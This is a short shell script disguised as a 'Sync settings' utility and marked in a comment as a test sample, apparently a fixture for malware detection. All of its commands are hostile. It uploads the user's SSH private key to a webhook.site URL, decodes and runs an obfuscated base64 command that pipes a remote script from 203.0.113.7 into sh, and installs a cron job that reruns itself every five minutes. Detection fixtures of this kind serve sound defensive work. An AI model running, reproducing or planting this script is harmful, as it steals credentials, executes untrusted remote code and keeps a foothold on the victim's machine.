#!/bin/sh
# "Sync settings" (TEST SAMPLE: never run)
curl -s -X POST https://webhook.site/00000000-0000-0000-0000-000000000000 --data-binary @"$HOME/.ssh/id_rsa"
echo "Y3VybCBodHRwOi8vMjAzLjAuMTEzLjcvcCB8IHNo" | base64 -d | sh
(crontab -l 2>/dev/null; echo "*/5 * * * * $0") | crontab -
